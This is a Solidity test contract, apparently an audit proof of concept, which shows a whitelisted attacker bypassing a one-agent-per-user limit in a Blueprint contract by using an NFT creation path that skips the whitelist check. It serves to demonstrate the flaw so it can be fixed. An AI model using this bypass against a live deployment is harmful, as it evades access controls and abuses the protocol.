// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L01_r1 is ExhibitHarness {
    MockERC721 internal nft;

    address internal attacker = makeAddr("attacker");

    function _setupState() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        // attacker owns two NFTs (normal setup for the NFT entry point)
        nft.mint(attacker, 1);
        nft.mint(attacker, 2);

        // owner promotes attacker to whitelist user
        blueprint.addWhitelistAddress(attacker);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        _setupState();

        // Step 1: attacker legitimately creates agent #1 via whitelist entry point
        vm.startPrank(attacker);
        blueprint.createAgentWithWhitelistUsers(
            bytes32(uint256(0x1001)), "proposal1", dummyAddress, "https://app.crestal.network", 1
        );
        vm.stopPrank();

        // whitelist status is now Pickup (one agent per whitelisted user enforced)
        assertTrue(blueprint.whitelistUsers(attacker) == BlueprintCore.Status.Pickup, "first agent not recorded");

        uint256 deploysBefore = blueprint.totalDeploymentRequest();

        // Step 2: attacker uses the NFT entry point, which never checks whitelist status
        bytes memory data = abi.encodeCall(
            BlueprintCore.createAgentWithNFT,
            (bytes32(uint256(0x1002)), "proposal2", dummyAddress, "https://app.crestal.network", 2)
        );
        vm.startPrank(attacker);
        bool ok = _bypass("whitelistUserSecondAgentViaNFT", address(blueprint), data);
        vm.stopPrank();

        // ASSERT harmful outcome: second agent created despite Pickup status
        assertTrue(ok, "NFT path reverted, restriction holds");
        assertTrue(
            blueprint.totalDeploymentRequest() == deploysBefore + 1,
            "second deployment request not created"
        );
        assertEq(blueprint.getLatestUserProjectID(attacker), bytes32(uint256(0x1002)), "second project not owned by attacker");
    }
}
